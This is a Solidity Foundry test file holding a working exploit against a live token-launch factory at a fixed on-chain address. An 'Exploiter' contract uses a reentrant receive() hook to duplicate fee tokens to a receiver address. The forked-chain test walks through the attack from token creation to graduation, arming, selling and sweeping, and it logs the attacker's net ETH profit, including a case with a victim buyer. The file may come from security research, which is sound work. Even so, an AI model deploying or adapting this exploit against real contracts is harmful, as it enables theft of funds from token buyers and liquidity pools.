// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); }
interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IPair is IERC20 { function token0() external view returns(address); function token1() external view returns(address); function getReserves() external view returns (uint112,uint112,uint32); }
interface IRouter { function swapExactTokensForETHSupportingFeeOnTransferTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external; }
interface IV1Factory {
    function createToken(string calldata name, string calldata symbol, uint256 initialBuyEth, address feeRecipient) external payable returns (address);
    function buy(address token, uint256 minTokensOut) external payable returns (uint256);
    function graduate(address token) external;
    function curves(address token) external view returns (uint256 virtualEth,uint256 realEth,uint256 tokenReserve,uint256 raiseTarget,uint256 lpEth,uint256 treasuryEth,uint256 k,bool ready,bool graduated,address creator,address feeRecipient);
    function WETH() external view returns(address);
    function uniFactory() external view returns(address);
    function router() external view returns(address);
    function ethUsdPrice() external view returns(uint256);
}
interface IUniFactory { function getPair(address,address) external view returns(address); }

contract Exploiter {
    IV1Factory public immutable factory;
    address public immutable owner;
    address public immutable receiver;
    address public token;
    address public pair;
    bool public armed;
    constructor(IV1Factory f, address _receiver) { factory = f; owner = msg.sender; receiver = _receiver; }
    function create(uint256 initialBuyEth) external payable {
        require(msg.sender == owner, "owner");
        token = factory.createToken{value: msg.value}("ReentTest", "REENT", initialBuyEth, address(this));
        pair = IUniFactory(factory.uniFactory()).getPair(token, factory.WETH());
    }
    function setPair() public { pair = IUniFactory(factory.uniFactory()).getPair(token, factory.WETH()); }
    function graduate() external { factory.graduate(token); setPair(); }
    function arm() external { require(msg.sender == owner); armed = true; }
    function disarm() external { require(msg.sender == owner); armed = false; }
    function sellDirect(address toPair, uint256 amount) external { require(msg.sender == owner, "owner"); IERC20(token).transfer(toPair, amount); }
    function sweepToken(address to) external { require(msg.sender == owner); IERC20(token).transfer(to, IERC20(token).balanceOf(address(this))); }
    receive() external payable {
        if (armed && msg.sender == token) {
            armed = false;
            uint256 bal = IERC20(token).balanceOf(address(this));
            if (bal > 0) IERC20(token).transfer(receiver, bal);
        }
    }
}

contract SelfFunded is Test {
    address constant F1 = 0x653a69C1Fc844bf6596A322a05E07151E36F46f4;
    address constant ATTACKER_EOA = address(0xA11CE);
    address constant RECEIVER = address(0xBEEF);
    address constant VICTIM = address(0xB0B);
    uint256 constant PIN = 145_900_999;
    IV1Factory f;
    address weth;
    address router;
    function setUp() public {
        vm.createSelectFork("https://robinhood.drpc.org", PIN);
        vm.deal(ATTACKER_EOA, 100 ether);
        vm.deal(VICTIM, 20 ether);
        f = IV1Factory(F1);
        weth = f.WETH();
        router = f.router();
    }
    function _path(address a, address b) internal pure returns (address[] memory p) { p = new address[](2); p[0]=a; p[1]=b; }
    function _sell(address who, address token, uint256 amt) internal returns (uint256 ethOut) {
        vm.startPrank(who);
        IERC20(token).approve(router, type(uint256).max);
        uint256 before = who.balance;
        IRouter(router).swapExactTokensForETHSupportingFeeOnTransferTokens(amt, 0, _path(token, weth), who, block.timestamp);
        vm.stopPrank();
        ethOut = who.balance - before;
    }
    function _run(bool useVictim) internal {
        emit log_named_uint("ethUsdPrice", f.ethUsdPrice());
        vm.prank(ATTACKER_EOA);
        Exploiter ex = new Exploiter(f, RECEIVER);
        vm.deal(address(ex), 1 ether);
        uint256 startAttacker = ATTACKER_EOA.balance + address(ex).balance + RECEIVER.balance;
        vm.prank(ATTACKER_EOA);
        ex.create{value: 0.3 ether}(0.3 ether);
        address token = ex.token();
        (,,,uint256 raiseT,,, ,, ,,) = f.curves(token);
        emit log_named_uint("raiseTarget", raiseT);
        // buyer reaches ready: either victim or attacker EOA
        address buyer = useVictim ? VICTIM : ATTACKER_EOA;
        uint256 buyerBefore = buyer.balance;
        vm.prank(buyer);
        f.buy{value: 15 ether}(token, 0);
        uint256 buyerSpent = buyerBefore - buyer.balance;
        emit log_named_uint("buyer spent", buyerSpent);
        uint256 buyerTok = IERC20(token).balanceOf(buyer);
        emit log_named_uint("buyer tokens", buyerTok);
        vm.prank(ATTACKER_EOA);
        ex.graduate();
        address pair = IUniFactory(f.uniFactory()).getPair(token, weth);
        (uint112 r0, uint112 r1,) = IPair(pair).getReserves();
        emit log_named_uint("WETH reserve post grad", IPair(pair).token0() == weth ? uint256(r0) : uint256(r1));
        emit log_named_uint("token reserve post grad", IPair(pair).token0() == weth ? uint256(r1) : uint256(r0));
        uint256 exBal = IERC20(token).balanceOf(address(ex));
        emit log_named_uint("exploiter token bal pre trigger", exBal);
        // sell 1/3 from contract to accrue fee tokens
        uint256 sell1 = exBal / 3;
        vm.prank(ATTACKER_EOA);
        ex.sellDirect(pair, sell1);
        emit log_named_uint("token fee tokens in contract", IERC20(token).balanceOf(token));
        vm.prank(ATTACKER_EOA);
        ex.arm();
        vm.prank(ATTACKER_EOA);
        ex.sellDirect(pair, 1e12);
        emit log_named_uint("receiver token bal after trigger", IERC20(token).balanceOf(RECEIVER));
        emit log_named_uint("exploiter token bal after trigger", IERC20(token).balanceOf(address(ex)));
        // sell duplicated receiver tokens
        if (!useVictim && buyer == ATTACKER_EOA) {
            // also sell attacker EOA's original bought tokens (not done for victim)
            uint256 eoaBal = IERC20(token).balanceOf(ATTACKER_EOA);
            emit log_named_uint("attacker EOA bought token bal", eoaBal);
            // sell via helper? ATTACKER_EOA EOA cannot easily approve inside test without prank; _sell handles
            if (eoaBal > 0) { uint256 out = _sell(ATTACKER_EOA, token, eoaBal); emit log_named_uint("attacker EOA sale ETH", out); }
        }
        uint256 recvBal = IERC20(token).balanceOf(RECEIVER);
        if (recvBal > 0) { uint256 out = _sell(RECEIVER, token, recvBal); emit log_named_uint("receiver sale ETH", out); }
        uint256 exBal2 = IERC20(token).balanceOf(address(ex));
        if (exBal2 > 0) {
            vm.prank(ATTACKER_EOA);
            ex.sweepToken(ATTACKER_EOA);
            uint256 out = _sell(ATTACKER_EOA, token, exBal2);
            emit log_named_uint("contract swept sale ETH", out);
        }
        // unwrap WETH held by attacker/receiver? Router sends ETH (not WETH) for swapExactTokensForETH... so no WETH
        emit log_named_uint("receiver ETH final", RECEIVER.balance);
        emit log_named_uint("attacker EOA ETH final", ATTACKER_EOA.balance);
        emit log_named_uint("exploiter contract ETH", address(ex).balance);
        emit log_named_uint("victim ETH final", VICTIM.balance);
        uint256 endAttacker = ATTACKER_EOA.balance + address(ex).balance + RECEIVER.balance;
        emit log_named_uint("attacker initial", startAttacker);
        emit log_named_uint("attacker final", endAttacker);
        emit log_named_int("attacker net ETH delta", int256(endAttacker) - int256(startAttacker));
        emit log_named_uint("buyer spent (self funded cost)", buyerSpent);
        // pair final reserves
        (uint112 r0b, uint112 r1b,) = IPair(pair).getReserves();
        emit log_named_uint("WETH reserve final", IPair(pair).token0() == weth ? uint256(r0b) : uint256(r1b));
    }
    function test_victim_baseline() public { _run(true); }
    function test_self_funded_attacker() public { _run(false); }
}
